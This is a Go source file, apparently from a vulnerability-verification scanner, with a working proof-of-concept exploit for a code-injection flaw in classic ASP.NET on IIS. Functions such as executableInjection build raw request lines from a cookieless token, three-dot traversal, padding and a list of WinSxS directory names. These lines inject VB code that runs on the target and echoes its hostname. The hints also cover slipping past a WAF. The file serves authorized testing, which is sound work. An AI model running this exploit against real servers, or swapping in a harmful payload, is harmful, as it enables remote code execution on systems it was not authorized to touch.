package main

// 注入验证（PoC）。
//
// 通过 rawhttp.go 的原始 socket 发送，请求行逐字节原样上送（反斜杠、?、%E2%80%A8、
// 连续 ... 与超长路径都不会被归一化）。
//
// 与 writeup / 公开 PoC 一致：注入 Shared Sub New，在页面实例化时先执行，
// 正文分两半写标记（NEMESIIS-R + CE:）+ 主机名，并响应头回写随机 canary（X-NemesiIS），
// r.Flush 后再 r.End。正文标记与响应头 canary 都是只有代码真正执行才会出现的证据，
// URL 回显永远凑不出这个组合，误报被彻底排除。

import (
	"context"
	"crypto/rand"
	"fmt"
	"net/url"
	"regexp"
	"strings"
	"time"
)

const (
	PoCNotRun             = "NOT_RUN"
	PoCInjectionConfirmed = "INJECTION_CONFIRMED"
	PoCInjectionSuspect   = "INJECTION_SUSPECT"
	PoCPatched            = "PATCHED"
	PoCBlocked            = "BLOCKED"
	PoCError              = "ERROR"
	PoCSkipped            = "SKIPPED"

	// pocCanaryHeader：注入代码在响应头写回一个随机 canary（X-NemesiIS: <nonce>）。
	// canary 是每次运行随机的十六进制串，只有代码真正执行才会在响应头出现该值，
	// 因此可作为“代码已执行”的独立证据（不依赖请求头、不依赖响应体）。
	pocCanaryHeader = "X-NemesiIS"
)

type PoCResult struct {
	Status     string       `json:"status"`
	Message    string       `json:"message"`
	Precheck   PoCPrecheck  `json:"precheck"`
	Requests   []PoCRequest `json:"requests,omitempty"`
	Hints      []string     `json:"hints,omitempty"`
	WAFHint    string       `json:"waf_hint,omitempty"`
	At         string       `json:"at,omitempty"`
	DurationMS int64        `json:"duration_ms"`
}

type PoCPrecheck struct {
	Baseline        int    `json:"baseline"`
	BaselineLen     int    `json:"baseline_len,omitempty"`
	Cookieless      string `json:"cookieless,omitempty"`       // 生效 / 未生效 / 被拦截 / 未知
	LegacyPath      string `json:"legacy_path,omitempty"`      // 接受 / 拒绝 / 被拦截 / 未知
	RequestLineLen  int    `json:"request_line_len,omitempty"` // 注入请求行的字节数（WAF 特征用）
	SentRawVerbatim bool   `json:"sent_raw_verbatim,omitempty"`
}

type PoCRequest struct {
	Method      string `json:"method"`
	Target      string `json:"target"` // 实际发出的请求行目标（原样）
	Status      int    `json:"status"`
	LineLen     int    `json:"line_len,omitempty"`
	Note        string `json:"note,omitempty"`
	RespLine    string `json:"resp_line,omitempty"`
	RequestRaw  string `json:"request_raw,omitempty"`  // 完整请求字节（供人工复核）
	ResponseRaw string `json:"response_raw,omitempty"` // 状态行 + 响应头 + 正文摘要
}

func (p PoCResult) Label() string {
	switch p.Status {
	case PoCInjectionConfirmed:
		return "注入确认"
	case PoCInjectionSuspect:
		return "注入疑似"
	case PoCPatched:
		return "未复现"
	case PoCBlocked:
		return "被拦截"
	case PoCSkipped:
		return "已跳过"
	case PoCError:
		return "验证失败"
	default:
		return "未验证"
	}
}

// pocTargets 构造探测请求行。dump 与实际发送共用同一份构造逻辑，
// 保证导出的模板就是真正发出去的字节。

// defaultWinSxSDirs 是 .NET Framework 4 自带的 aspnet_webadmin/default.aspx 所在
// WinSxS 目录名（无 Language 指令，默认按 VB 编译）。目录名随 .NET 累计更新变化，
// 这里内置 writeup 与公开 PoC 覆盖的 x86 / amd64 常见版本。
// defaultWinSxSDirs 是 aspnet_webadmin/default.aspx 的 WinSxS 目录名候选表。
// 路径看似随机，其实几乎不变（WinSxS 尾部哈希无法离线推导，只能枚举）。
// 本表 35 条全部来自公开 PoC / install.wim 实测（bdziyi、AabyssZG、dinosn、cssxn 等），
// 顺序：amd64 优先 → 现役 Server 优先 → 离线包 → Win7/Win8/2012 → netfx(2.0/3.5) 排最后。
// 注：netfx- 前缀（.NET 2.0/3.5）的 default.aspx 多为 4349B 未压缩 C# 页（非 DCS），命中率低。
var defaultWinSxSDirs = []string{
	// ============ amd64（64 位应用池） ============
	// Server 2016
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
	// Server 2019
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
	// Server 2022
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
	// Server 2025
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
	// .NET 4.8.1 amd64
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
	// 离线包 .NET 4.7.2 amd64
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
	// 离线包 .NET 4.8.1 amd64
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
	// 离线包 .NET 4.8 amd64
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
	// Win7 .NET 4.8 amd64
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",

	// ============ x86（32 位应用池 / WOW64） ============
	// Server 2016
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
	// Server 2019
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
	// Server 2022
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
	// Server 2025
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
	// .NET 4.8.1 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
	// 离线包 .NET 4.8.1 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
	// 离线包 .NET 4.8 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
	// 离线包 .NET 4.7.2 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
	// 离线包 .NET 4.7.1 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
	// 离线包 .NET 4.7 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
	// 离线包 .NET 4.6.2 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
	// Win8.1/2012R2 .NET 4.8 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
	// Win8.1/2012R2 .NET 4.7.2 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
	// Win8.1/2012R2 .NET 4.7.1 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
	// Win8.1/2012R2 .NET 4.7 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
	// Win8.1/2012R2 .NET 4.6.2 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
	// Win8/2012 .NET 4.8 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
	// Win8/2012 .NET 4.7.2 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
	// Win8/2012 .NET 4.7.1 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
	// Win8/2012 .NET 4.7 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
	// Win8/2012 .NET 4.6.2 x86
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",

	// ============ netfx- 前缀（.NET 2.0/3.5 组件，多为未压缩 C# 页，命中率低） ============
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
}

// splitAppFile 把页面路径拆成"应用路径前缀 + 文件名"，
// 让 (X(A)) 与三点遍历填充插到子应用路径之后（如 /lab/(X(A))/...），而不是错误地插到根。
func splitAppFile(page string) (appPath, file string) {
	p := strings.TrimPrefix(page, "/")
	if i := strings.LastIndex(p, "/"); i >= 0 {
		return "/" + p[:i+1], p[i+1:]
	}
	return "/", p
}

// legacyPadLen 计算三点遍历前置探测的填充长度：让 URL 路径总长稳定在 ~255 字节。
// 物理路径 = webroot + URL 路径，需 >259 触发 IsSuspiciousPhysicalPath 的 pathTooLong
// 回退分支（该分支不检查 ...，旧版路径处理才会真正生效）；同时 URL 需 <260（默认 maxUrlLength）。
func legacyPadLen(appPath, file string) int {
	if n := 255 - len(appPath) - len("/.../") - len(file); n > 0 {
		return n
	}
	return 0
}

// executableInjection 构造可执行注入（Shared Sub New），与实测命中的公开 PoC 一致：
//  1. 正文分两半写标记（NEMESIIS-R + CE:）+ 主机名，URL 回显凑不出连续串；
//  2. 响应头写回随机 canary（X-NemesiIS: <nonce>），作为“代码已执行”的第二证据；
//  3. r.Flush 后再 r.End，确保“leading ..”异常抛出前，已写内容被提交到线上。
func executableInjection(appPath, nonce, winsxsDir string, dots int) string {
	if dots <= 0 {
		dots = 8
	}
	ls := "%E2%80%A8"
	lq := "%E2%80%9C"
	rq := "%E2%80%9D"
	body := []string{
		":" + rq + ",1)",
		"%23If%20P=0",
		"End%20Sub",
		"Shared%20Sub%20New",
		"Dim%20r=HttpContext.Current.Response",
		"r.Write(" + lq + "NEMESIIS-R" + rq + ")",
		"r.Write(" + lq + "CE:" + rq + ")",
		"r.Write(System.Environment.MachineName)",
		"r.Headers(" + lq + pocCanaryHeader + rq + ")=" + lq + nonce + rq,
		"r.Flush",
		"r.End",
		"End%20Sub",
		"Sub%20R(__ctrl)",
		"%23Const%20P=1",
		"%23EndIf",
		"'" + nonce,
	}
	// PathInfo 里 "\\.." 的个数必须正好等于归一化前的段数：
	// 1(注入段) + dots("...") + 4(Windows/WinSxS/<dir>/default.aspx) + 1("s"*42 填充段)。
	pathinfoDepth := 1 + dots + 4 + 1
	return appPath + "(X(A))/" + strings.Join(body, ls) +
		strings.Repeat("/...", dots) + "/Windows/WinSxS/" + winsxsDir +
		"/default.aspx/" + strings.Repeat("s", 42) + "/..?" + strings.Repeat("\\..", pathinfoDepth) + "?x"
}

func injectionTargets(appPath, nonce string, dirs []string, dots int) []string {
	out := make([]string, 0, len(dirs))
	for _, d := range dirs {
		out = append(out, executableInjection(appPath, nonce, d, dots))
	}
	return out
}

func pocTargets(page, nonce string, dots int) (baseline, cookieless, legacy string, injections []string) {
	appPath, file := splitAppFile(page)
	pad := strings.Repeat("B", legacyPadLen(appPath, file))
	baseline = appPath + file
	cookieless = appPath + "(X(A))/" + file
	legacy = appPath + pad + "/.../" + file
	injections = injectionTargets(appPath, nonce, defaultWinSxSDirs, dots)
	return
}

// randomHex 生成 n 字节小写十六进制随机串（crypto/rand），作为每次探测的 nonce。
func randomHex(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%0*x", n*2, time.Now().UnixNano()&((1<<uint(4*n))-1))
	}
	const hex = "0123456789abcdef"
	for i, c := range b {
		b[i] = hex[c&0x0f]
	}
	return string(b)
}

// shortWinSxS 把 WinSxS 目录名压缩成 "x86 4.0.15920.100" 便于展示。
func shortWinSxS(dir string) string {
	parts := strings.Split(dir, "_")
	arch := parts[0]
	for _, p := range parts[1:] {
		// 版本号形如 4.0.15806.0 / 10.0.19041.1 / 6.3.9600.16384
		if strings.HasPrefix(p, "4.0.") || strings.HasPrefix(p, "10.0.") || strings.HasPrefix(p, "6.3.") {
			return arch + " " + p
		}
	}
	return dir
}

// pocStatusRank 用于多个注入请求的结论合并：数值越大越确定/越值得展示。
func pocStatusRank(s string) int {
	switch s {
	case PoCInjectionConfirmed:
		return 4
	case PoCInjectionSuspect:
		return 3
	case PoCBlocked:
		return 2
	case PoCPatched:
		return 1
	default:
		return 0
	}
}

// rceMarkerRe 匹配真正执行代码后的正文回显：NEMESIIS-RCE:<主机名>。
// 标记在注入体里分两半写（NEMESIIS-R + CE:），URL 回显永远凑不出连续串。
var rceMarkerRe = regexp.MustCompile(`NEMESIIS-RCE:([^\s<>&"']{1,63})`)

// classifyInjection 对单个注入请求的响应给出结论。
// canary 为本次运行的随机十六进制串：响应头 X-NemesiIS 回显该值，说明代码确实执行。
func classifyInjection(ir *rawResponse, canary string) (string, string) {
	body := string(ir.Body)
	lowBody := strings.ToLower(body)
	lowHdr := strings.ToLower(ir.HeaderRaw)
	switch {
	case ir.Status == 403 || ir.Status == 406 || ir.Status == 429 || ir.Status == 501 ||
		strings.Contains(lowBody, "request rejected") || strings.Contains(lowBody, "access denied") ||
		strings.Contains(lowBody, "modsecurity") || strings.Contains(lowHdr, "mod_security"):
		return PoCBlocked, fmt.Sprintf("请求被拦截层拒绝（HTTP %d），无法判定漏洞状态", ir.Status)
	case canary != "" && strings.TrimSpace(ir.Get(pocCanaryHeader)) == canary:
		return PoCInjectionConfirmed, fmt.Sprintf("注入的 Shared Sub New 已执行：响应头 %s 回显 canary %s（HTTP %d，注入行 %d 字节）",
			pocCanaryHeader, canary, ir.Status, ir.RequestLineLen)
	case rceMarkerRe.MatchString(body):
		m := rceMarkerRe.FindString(body)
		return PoCInjectionConfirmed, fmt.Sprintf("注入的 Shared Sub New 已执行：回显 %s（HTTP %d，注入行 %d 字节）",
			m, ir.Status, ir.RequestLineLen)
	case ir.Status == 500 && (strings.Contains(lowBody, "compiler error") || strings.Contains(lowBody, "compilermessage") ||
		strings.Contains(lowBody, "bc30") || strings.Contains(lowBody, "vbc") ||
		strings.Contains(lowBody, "temporary asp.net files")):
		return PoCInjectionSuspect, fmt.Sprintf("返回 ASP.NET 编译错误（HTTP %d），未回显执行标记，需人工复核", ir.Status)
	case ir.Status == 500:
		// 500 也可能是错误被 customErrors（默认 RemoteOnly）遮蔽后的通用错误页。
		// 远程无法区分，保守按“疑似”处理，不要误判成已修复。
		return PoCInjectionSuspect, fmt.Sprintf("返回 HTTP 500（%d），但未回显执行标记，可能被 customErrors 遮蔽，需人工复核", ir.Status)
	case ir.Status == 400 || ir.Status == 404 || ir.Status == 405:
		return PoCPatched, fmt.Sprintf("特制路径未被编译管线接受（HTTP %d），未复现注入", ir.Status)
	default:
		return PoCPatched, fmt.Sprintf("响应与基线一致（HTTP %d），未观察到执行效果", ir.Status)
	}
}

// RunPoC 对已完成指纹识别的目标执行：前置条件 + 非执行注入探测。
// 全程使用原始 socket，请求行原样发送。
func RunPoC(ctx context.Context, cfg *config, t Result) *PoCResult {
	start := time.Now()
	out := &PoCResult{Status: PoCNotRun, At: time.Now().Format(time.RFC3339), DurationMS: 0}

	if !cfg.pocAck {
		out.Status = PoCSkipped
		out.Message = "未确认授权（需要 -poc-ack / 页面勾选授权），已跳过"
		return out
	}
	if t.Verdict != VerdictAspnetConfirmed && t.Verdict != VerdictAspnetSuspect {
		out.Status = PoCSkipped
		out.Message = "非 IIS + 经典 ASP.NET，无需验证"
		return out
	}
	if t.Impact.Level == LevelNotAffected {
		out.Status = PoCSkipped
		out.Message = "版本指纹显示已修复或不在影响面内"
		return out
	}

	hostport := t.Host
	if hostport == "" {
		out.Status = PoCError
		out.Message = "缺少目标主机"
		return out
	}
	scheme := t.Scheme
	if scheme == "" {
		scheme = "http"
	}
	page := pagePath(t)
	if cfg.pocAspx != "" {
		page = cfg.pocAspx
		if !strings.HasPrefix(page, "/") {
			page = "/" + page
		}
	}
	out.Precheck.SentRawVerbatim = true

	nonce := randomHex(8)
	dots := cfg.pocDots
	if dots <= 0 {
		dots = 8
	}
	baselineTarget, cookielessTarget, legacyTarget, injTargets := pocTargets(page, nonce, dots)
	appPath, _ := splitAppFile(page)
	dirs := defaultWinSxSDirs
	if len(cfg.winSxSDirs) > 0 {
		dirs = cfg.winSxSDirs
		injTargets = injectionTargets(appPath, nonce, dirs, dots)
	}

	req := func(target, note string, headers map[string]string) (*rawResponse, error) {
		if err := ctx.Err(); err != nil {
			return nil, err
		}
		resp, err := rawGetH(cfg, scheme, hostport, target, headers)
		if err != nil {
			out.Requests = append(out.Requests, PoCRequest{Method: "GET", Target: target, Note: note + "（失败: " + err.Error() + "）", LineLen: len(target)})
			return nil, err
		}
		out.Requests = append(out.Requests, PoCRequest{
			Method: "GET", Target: target, Status: resp.Status,
			LineLen: resp.RequestLineLen, Note: note, RespLine: resp.StatusLine,
			RequestRaw: resp.RequestRaw, ResponseRaw: resp.ResponseRaw,
		})
		return resp, nil
	}

	// 1) 基线
	base, err := req(baselineTarget, "基线", nil)
	if err != nil {
		out.Status = PoCError
		out.Message = "基线请求失败: " + err.Error()
		out.DurationMS = time.Since(start).Milliseconds()
		out.Hints = precheckHints(out)
		return out
	}
	out.Precheck.Baseline = base.Status
	out.Precheck.BaselineLen = len(base.Body)

	// 2) cookieless token：(X(A)) 是否被 aspnet_filter.dll 透明剥离
	cs, err := req(cookielessTarget, "(X(A)) token", nil)
	if err == nil {
		switch {
		case cs.Status == 403 || cs.Status == 406 || cs.Status == 429:
			out.Precheck.Cookieless = "被拦截"
		case base.Status < 400 && cs.Status == base.Status:
			out.Precheck.Cookieless = "生效"
		case cs.Status == 400 || cs.Status == 404:
			out.Precheck.Cookieless = "未生效"
		}
	}

	// 3) 旧版路径处理：/<250字节>/.../page 是否被接受（纯路径，无注入字符）
	ls, err := req(legacyTarget, "三点遍历", nil)
	if err == nil {
		switch {
		case ls.Status == 403 || ls.Status == 406 || ls.Status == 429:
			out.Precheck.LegacyPath = "被拦截"
		case base.Status < 400 && ls.Status == base.Status:
			out.Precheck.LegacyPath = "接受"
		case ls.Status == 400 || ls.Status == 404 || ls.Status == 500:
			out.Precheck.LegacyPath = "拒绝"
		}
	}
	if base.Status >= 400 {
		// 基线本身就不可用，前置条件无从判断
		out.Precheck.Cookieless = softUnknown(out.Precheck.Cookieless, "生效")
		out.Precheck.LegacyPath = softUnknown(out.Precheck.LegacyPath, "接受")
	}

	// 4) 注入探测：逐个 WinSxS 目录尝试，注入 Shared Sub New（页面实例化时执行，r.End 后结束响应）。
	// 不同 .NET 累计更新的目录名不同，逐个尝试可避免单个目录名不匹配导致漏报。
	bestStatus, bestMessage, bestLen := PoCError, "", len(injTargets[0])
	var lastErr error
	for i, inj := range injTargets {
		if ctx.Err() != nil {
			break
		}
		note := "注入探测 " + shortWinSxS(dirs[i])
		ir, ierr := req(inj, note, nil)
		if ierr != nil {
			lastErr = ierr
			// 连接被重置/超时多为应用池重启或代理短暂断连，稍等后重试一次。
			if strings.Contains(ierr.Error(), "reset") || strings.Contains(ierr.Error(), "timeout") ||
				strings.Contains(ierr.Error(), "broken pipe") || strings.Contains(ierr.Error(), "EOF") {
				time.Sleep(800 * time.Millisecond)
				if ctx.Err() == nil {
					ir, ierr = req(inj, note+"（重试）", nil)
				}
			}
			if ierr != nil {
				continue
			}
		}
		st, msg := classifyInjection(ir, nonce)
		if pocStatusRank(st) > pocStatusRank(bestStatus) {
			bestStatus, bestMessage, bestLen = st, msg, ir.RequestLineLen
		}
		if st == PoCInjectionConfirmed {
			break
		}
	}
	out.DurationMS = time.Since(start).Milliseconds()
	out.Precheck.RequestLineLen = bestLen
	if bestMessage == "" {
		out.Status = PoCError
		if lastErr != nil {
			out.Message = "注入探测请求失败: " + lastErr.Error()
		} else {
			out.Message = "注入探测请求失败（上下文已取消）"
		}
	} else {
		out.Status = bestStatus
		out.Message = bestMessage
	}
	out.Hints = precheckHints(out)
	return out
}

// softUnknown 在基线不可用时把"生效/接受"这类正面结论降级为未知。
func softUnknown(v, positive string) string {
	if v == positive || v == "" {
		return "未知"
	}
	return v
}

// precheckHints 给出"无回显时怎么排查"的清单（对应公告与 writeup 的排查项）。
func precheckHints(out *PoCResult) []string {
	var h []string
	switch out.Precheck.Cookieless {
	case "未生效":
		h = append(h, "cookieless 未生效：aspnet_filter.dll 可能未加载，或前置层已改写 (X(A)) token")
	case "被拦截":
		h = append(h, "中间设备拦截了 (X(A)) token：WAF/反向代理可能在归一化或丢弃该片段")
	}
	switch out.Precheck.LegacyPath {
	case "拒绝":
		h = append(h, "三点遍历被拒：应用可能 targetFramework ≥ 4.6.2，或 Switch.System.IO.UseLegacyPathHandling=false，或已装 2026-12-08 补丁")
	case "被拦截":
		h = append(h, "中间设备拦截了 ... 遍历：检查 WAF 对连续点号的规则")
	}
	switch out.Status {
	case PoCPatched:
		h = append(h,
			"确认目标是否已安装 2026-12-08 .NET Framework 累积更新（装完需重启）",
			"WinSxS 下 aspnet_webadmin 目录名/版本可能不在内置列表内（内置 35 个常见 4.x / 2.0 / 3.5 目录名），可用 -winsxs 指定目标机实际目录名",
			"确认请求是否被 HTTP 客户端/代理改写了 ? 或反斜杠（本工具已用原始 socket，请核对抓包）",
			"确认目标不是 ASP.NET Core / .NET 5+（不受影响）")
	case PoCBlocked:
		h = append(h,
			"WAF 可能阻断了 %E2%80%A8 / %E2%80%9D / ... 组合：查 WAF 日志确认命中哪条规则",
			"若确需验证，请在自有测试环境绕过 WAF 直连 IIS 复测")
	case PoCInjectionSuspect:
		h = append(h,
			"未回显执行标记：可能错误页被定制、或注入点被部分转义，需人工看响应正文与 IIS 日志",
			"若仅返回通用 500：目标可能启用了 customErrors（默认 RemoteOnly），远程看不到错误详情；可在服务器侧临时关闭 customErrors 或查事件日志/IIS 日志确认")
	}
	return h
}

// pagePath 取一个已存在、可编译的页面路径用于探测。
func pagePath(t Result) string {
	cands := []string{}
	if t.FinalURL != "" {
		if u, err := url.Parse(t.FinalURL); err == nil && u.Path != "" {
			cands = append(cands, u.Path)
		}
	}
	if u, err := url.Parse(t.Target); err == nil && u.Path != "" {
		cands = append(cands, u.Path)
	}
	for _, c := range cands {
		lc := strings.ToLower(c)
		if strings.Contains(lc, ".aspx") || strings.Contains(lc, ".ashx") {
			return c
		}
	}
	if len(cands) > 0 {
		return cands[0]
	}
	return "/"
}
